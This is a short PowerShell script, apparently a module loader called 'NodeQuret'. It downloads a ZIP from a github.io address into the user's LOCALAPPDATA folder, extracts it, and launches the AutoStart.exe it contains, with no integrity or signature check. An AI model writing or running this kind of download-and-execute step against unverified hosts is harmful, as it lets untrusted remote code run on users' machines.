# NodeQuret Independent Module
$nodeDir = Join-Path $env:LOCALAPPDATA "winreptool\nodequret"
$zipUrl = "https://efedrive974-sudo.github.io/psp@1.2/powershell/data/nodequret.zip" # ZIP linkini kontrol et
$zipFile = Join-Path $nodeDir "data.zip"

Write-Host "[>] NodeQuret Process Started..." -ForegroundColor Magenta

if (!(Test-Path $nodeDir)) { New-Item -ItemType Directory -Path $nodeDir -Force | Out-Null }

try {
    Write-Host "[+] Downloading ZIP..." -ForegroundColor Cyan
    Invoke-WebRequest -Uri $zipUrl -OutFile $zipFile -ErrorAction Stop

    Write-Host "[+] Extracting..." -ForegroundColor Cyan
    Expand-Archive -Path $zipFile -DestinationPath $nodeDir -Force
    Remove-Item $zipFile

    $exeFile = Get-ChildItem -Path $nodeDir -Filter "AutoStart.exe" -Recurse | Select-Object -First 1
    if ($exeFile) {
        Write-Host "[!] Launching AutoStart.exe..." -ForegroundColor Green
        Start-Process $exeFile.FullName
    } else {
        Write-Host "[-] AutoStart.exe not found in $nodeDir" -ForegroundColor Red
    }
} catch {
    Write-Host "[-] Error: Check your internet or ZIP link!" -ForegroundColor Red
}
